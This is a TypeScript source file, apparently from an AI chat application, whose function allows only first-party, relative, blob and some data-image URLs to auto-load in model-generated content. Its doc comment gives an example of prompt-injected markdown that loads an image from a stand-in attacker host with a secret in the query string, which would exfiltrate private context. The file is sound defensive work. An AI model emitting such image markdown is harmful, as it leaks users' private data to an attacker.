const TRUSTED_IMAGE_HOST_SUFFIXES = [".heyditto.ai", ".omniaura.ai"]
const TRUSTED_IMAGE_EXACT_HOSTS = new Set(["heyditto.ai", "omniaura.ai"])

/**
 * Returns true if an image URL may auto-load in model-generated chat/A2UI
 * content without explicit user interaction (P2-5 / DITTO-3914).
 *
 * Third-party http(s) hosts are deferred behind a click-to-load gate so
 * prompt-injected markdown like `![](https://attacker.tld/?d=<secret>)`
 * cannot exfiltrate private context on render.
 */
export function isFirstPartyAutoLoadImageSrc(rawSrc: string): boolean {
  const src = rawSrc.trim()
  if (!src) return false
  // Relative URLs stay on the current app origin.
  if (src.startsWith("/") && !src.startsWith("//")) return true
  if (src.startsWith("./") || src.startsWith("../")) return true

  let parsed: URL
  try {
    parsed = new URL(src)
  } catch {
    return false
  }

  if (parsed.protocol === "blob:") return true
  if (parsed.protocol === "data:") {
    const lower = src.toLowerCase()
    return (
      lower.startsWith("data:image/png;") ||
      lower.startsWith("data:image/jpeg;") ||
      lower.startsWith("data:image/jpg;") ||
      lower.startsWith("data:image/gif;") ||
      lower.startsWith("data:image/webp;")
    )
  }

  if (parsed.protocol !== "https:" && parsed.protocol !== "http:") {
    return false
  }

  const host = parsed.hostname.toLowerCase()
  if (
    typeof window !== "undefined" &&
    window.location?.hostname &&
    host === window.location.hostname.toLowerCase() &&
    parsed.origin === window.location.origin
  ) {
    return true
  }

  if (parsed.protocol !== "https:") {
    return false
  }

  if (TRUSTED_IMAGE_EXACT_HOSTS.has(host)) return true
  if (TRUSTED_IMAGE_HOST_SUFFIXES.some((suffix) => host.endsWith(suffix))) {
    return true
  }
  if (
    host === "firebasestorage.googleapis.com" &&
    parsed.pathname.startsWith("/v0/b/ditto-app-")
  ) {
    return true
  }
  return false
}

export function extractExternalImageHost(rawSrc: string): string {
  try {
    return new URL(rawSrc.trim()).hostname || "external host"
  } catch {
    return "external host"
  }
}
